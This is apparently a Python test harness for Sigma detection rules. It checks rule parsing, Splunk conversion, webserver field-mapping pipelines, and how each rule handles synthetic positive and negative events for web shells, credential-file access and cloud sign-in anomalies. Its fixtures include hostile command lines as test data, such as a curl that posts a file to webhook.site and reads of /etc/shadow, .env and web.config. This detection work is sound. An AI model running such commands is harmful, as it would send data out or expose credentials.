"""Check Sigma behavior rules: every file parses and converts, and base rules match
synthetic positive events and ignore negative ones. Correlation thresholds are
checked for structure only; replay them in your SIEM."""
import ast
import re
import sys
from pathlib import Path

import yaml
from sigma.backends.splunk import SplunkBackend
from sigma.collection import SigmaCollection
from sigma.processing.pipeline import ProcessingPipeline

ROOT = Path(__file__).resolve().parents[1]
CANONICAL_WEB_FIELDS = ("cs-uri-stem", "sc-status", "c-useragent", "c-ip", "cs-host")
EXPECTED_PIPELINE_FIELDS = {
    "apache_access.yml": ("url_path", "status", "http_user_agent", "clientip", "vhost"),
    "nginx_access.yml": ("uri", "status", "http_user_agent", "remote_addr", "host"),
    "aws_alb.yml": ("request_url_path", "elb_status_code", "user_agent", "client_ip", "domain_name"),
}


def field_match(event, key, expected):
    field, *mods = key.split("|")
    if "exists" in mods:
        return (event.get(field) not in (None, "")) == bool(expected)
    value = event.get(field)
    if value is None:
        return False
    values = expected if isinstance(expected, list) else [expected]
    value_text = str(value).lower()
    for item in values:
        item_text = str(item).lower()
        if "contains" in mods and item_text in value_text:
            return True
        if "endswith" in mods and value_text.endswith(item_text):
            return True
        if "startswith" in mods and value_text.startswith(item_text):
            return True
        if not mods and value_text == item_text:
            return True
    return False


def selection_match(event, selection):
    return all(field_match(event, key, expected) for key, expected in selection.items())


def _eval_bool_ast(node):
    if isinstance(node, ast.Expression):
        return _eval_bool_ast(node.body)
    if isinstance(node, ast.Constant) and isinstance(node.value, bool):
        return node.value
    if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.Not):
        return not _eval_bool_ast(node.operand)
    if isinstance(node, ast.BoolOp) and isinstance(node.op, (ast.And, ast.Or)):
        vals = [_eval_bool_ast(v) for v in node.values]
        return all(vals) if isinstance(node.op, ast.And) else any(vals)
    raise ValueError(f"Unsupported condition expression node: {ast.dump(node)}")


def rule_match(rule, event):
    detection = dict(rule["detection"])
    condition = detection.pop("condition")
    names = list(detection)

    expression = condition
    for match in re.finditer(r"(1|all) of (\S+)", condition):
        quant = match.group(1)
        pattern = match.group(2)
        picked = [n for n in names if re.fullmatch(pattern.replace("*", ".*"), n)]
        values = [selection_match(event, detection[n]) for n in picked]
        result = any(values) if quant == "1" else all(values)
        expression = expression.replace(match.group(0), str(result))
    for name in sorted(names, key=len, reverse=True):
        expression = re.sub(rf"\b{re.escape(name)}\b", str(selection_match(event, detection[name])), expression)
    return _eval_bool_ast(ast.parse(expression, mode="eval"))


CASES = {
    "artex_web_shell_linux": (
        [{"ParentImage": "/usr/sbin/php-fpm8.2", "Image": "/bin/sh"},
         {"ParentImage": "/usr/sbin/apache2", "Image": "/usr/bin/bash"},
         {"ParentImage": "/usr/bin/java", "ParentCommandLine": "java -Dcatalina.home=/opt/tomcat", "Image": "/bin/bash"}],
        [{"ParentImage": "/usr/sbin/sshd", "Image": "/bin/bash"},
         {"ParentImage": "/usr/bin/java", "ParentCommandLine": "java -jar build.jar", "Image": "/bin/bash"},
         {"ParentImage": "/usr/sbin/apache2", "Image": "/usr/bin/ls"}]),
    "artex_web_shell_windows": (
        [{"ParentImage": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "Image": "C:\\Windows\\System32\\cmd.exe"}],
        [{"ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\cmd.exe"}]),
    "artex_web_downloader_linux": (
        [{"ParentImage": "/usr/sbin/apache2", "Image": "/usr/bin/curl"},
         {"ParentImage": "/usr/sbin/php-fpm8.1", "Image": "/usr/bin/nc"}],
        [{"ParentImage": "/usr/sbin/cron", "Image": "/usr/bin/curl"}]),
    "artex_db_process_writes_script": (
        [{"Image": "/usr/sbin/mysqld", "TargetFilename": "/var/www/html/x1.php"}],
        [{"Image": "/usr/sbin/mysqld", "TargetFilename": "/var/lib/mysql/ibdata1"}]),
    "artex_web_process_writes_script": (
        [{"Image": "/usr/sbin/php-fpm8.2", "TargetFilename": "/var/www/html/s3.php"},
         {"Image": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "TargetFilename": "C:\\inetpub\\wwwroot\\a2.aspx"}],
        [{"Image": "/usr/sbin/php-fpm8.2", "TargetFilename": "/var/www/html/logo.png"}]),
    "artex_secret_file_access": (
        [{"Image": "/bin/cat", "CommandLine": "cat /etc/shadow"},
         {"Image": "/bin/grep", "CommandLine": "grep KEY /srv/app/.env"},
         {"Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd /c type C:\\inetpub\\wwwroot\\web.config"}],
        [{"Image": "/bin/cat", "CommandLine": "cat /etc/hostname"},
         {"Image": "/bin/ls", "CommandLine": "ls /etc/shadow"}]),
    "artex_webhook_site_process": (
        [{"CommandLine": "curl -s https://webhook.site/abc-123 -d @out"}],
        [{"CommandLine": "curl https://example.com"}]),
    "artex_webhook_site_dns": (
        [{"QueryName": "webhook.site"}, {"QueryName": "x.webhook.site"}],
        [{"QueryName": "notwebhook.example"}]),
    "artex_spn_credential_added": (
        [{"properties.message": "Add service principal credentials"}],
        [{"properties.message": "Add user"}]),
    "artex_role_assignment_by_app": (
        [{"properties.message": "Add member to role", "InitiatedByApp": "app-1"}],
        [{"properties.message": "Add member to role"},
         {"properties.message": "Add user", "InitiatedByApp": "app-1"}]),
    "artex_spn_signin_secret_failure": (
        [{"ResultType": "7000215"}, {"ResultType": "7000222"}],
        [{"ResultType": "0"}]),
    "artex_failed_signin_azure": (
        [{"ResultType": "50126"}], [{"ResultType": "0"}]),
    "artex_failed_logon_windows": (
        [{"EventID": 4625, "TargetUserName": "svc-app"}],
        [{"EventID": 4625, "TargetUserName": "HOST1$"}, {"EventID": 4624, "TargetUserName": "svc-app"}]),
    "artex_remote_logon": (
        [{"EventID": 4624, "LogonType": 3, "TargetUserName": "svc-app", "IpAddress": "192.0.2.5"},
         {"EventID": 4624, "LogonType": 10, "TargetUserName": "alice", "IpAddress": "192.0.2.6"}],
        [{"EventID": 4624, "LogonType": 2, "TargetUserName": "alice", "IpAddress": "192.0.2.6"},
         {"EventID": 4624, "LogonType": 3, "TargetUserName": "HOST1$", "IpAddress": "192.0.2.5"},
         {"EventID": 4624, "LogonType": 3, "TargetUserName": "ANONYMOUS LOGON", "IpAddress": "192.0.2.5"},
         {"EventID": 4624, "LogonType": 3, "TargetUserName": "svc-app", "IpAddress": "-"}]),
    "artex_http_error_response": (
        [{"sc-status": 404}, {"sc-status": 403}], [{"sc-status": 200}]),
    "artex_scanner_tool_ua": (
        [{"c-useragent": "Mozilla/5.0 (compatible; Nuclei - Open-source project)"},
         {"c-useragent": "sqlmap/1.8"}, {"c-useragent": "Mozilla/5.0 HeadlessChrome/120"}],
        [{"c-useragent": "Mozilla/5.0 Chrome/120 Safari/537.36"}]),
    "artex_api_http_401": (
        [{"sc-status": 401, "cs-uri-stem": "/api/v1/users"},
         {"sc-status": 401, "cs-uri-stem": "/graphql"},
         {"sc-status": 401, "cs-uri-stem": "/oauth/token"}],
        [{"sc-status": 200, "cs-uri-stem": "/api/v1/users"},
         {"sc-status": 403, "cs-uri-stem": "/api/v1/users"},
         {"sc-status": 401, "cs-uri-stem": "/login.html"}]),
    "artex_api_http_200": (
        [{"sc-status": 200, "cs-uri-stem": "/v2/orders"},
         {"sc-status": 200, "cs-uri-stem": "/auth/session"},
         {"sc-status": 200, "cs-uri-stem": "/rest/items"}],
        [{"sc-status": 401, "cs-uri-stem": "/v2/orders"},
         {"sc-status": 200, "cs-uri-stem": "/assets/main.js"}]),
}


def main():
    rule_paths = [p for p in sorted((ROOT / "sigma").rglob("*.yml")) if "pipelines" not in p.parts]
    joined_yaml = "\n---\n".join(p.read_text() for p in rule_paths)
    collection = SigmaCollection.from_yaml(joined_yaml)
    if collection.errors:
        raise SystemExit(f"Sigma parse errors: {collection.errors}")
    SplunkBackend().convert(collection)

    rules = {}
    for path in rule_paths:
        rule = yaml.safe_load(path.read_text())
        if rule.get("name"):
            rules[rule["name"]] = rule
    failures = []
    for name, (positive, negative) in CASES.items():
        for event in positive:
            if not rule_match(rules[name], event):
                failures.append(f"{name}: expected match for {event}")
        for event in negative:
            if rule_match(rules[name], event):
                failures.append(f"{name}: unexpected match for {event}")
    for name, rule in rules.items():
        if "correlation" in rule:
            for ref in rule["correlation"]["rules"]:
                if ref not in rules:
                    failures.append(f"{name}: unknown base rule {ref}")

    pipeline_dir = ROOT / "sigma" / "pipelines"
    pipeline_paths = sorted(pipeline_dir.glob("*.yml"))
    if {p.name for p in pipeline_paths} != set(EXPECTED_PIPELINE_FIELDS):
        failures.append(f"unexpected pipeline files: {[p.name for p in pipeline_paths]}")
    for pipe_path in pipeline_paths:
        pipeline = ProcessingPipeline.from_yaml(pipe_path.read_text())
        converted = SplunkBackend(processing_pipeline=pipeline).convert(SigmaCollection.from_yaml(joined_yaml))
        combined_queries = "\n".join(converted)
        for unmapped in CANONICAL_WEB_FIELDS:
            if unmapped in combined_queries:
                failures.append(f"{pipe_path.name}: unmapped webserver field {unmapped} remained in query")
        for mapped in EXPECTED_PIPELINE_FIELDS.get(pipe_path.name, ()):
            if not re.search(rf"\b{re.escape(mapped)}\b", combined_queries):
                failures.append(f"{pipe_path.name}: expected mapped field {mapped} missing from converted queries")

    if failures:
        raise SystemExit("\n".join(failures))
    print(f"Sigma behavior: {sum(len(p)+len(n) for p, n in CASES.values())} fixture events over "
          f"{len(CASES)} base rules, {sum('correlation' in r for r in rules.values())} correlations linked, "
          f"{len(pipeline_paths)} webserver pipelines verified, Splunk conversion OK.")


if __name__ == "__main__":
    sys.exit(main())
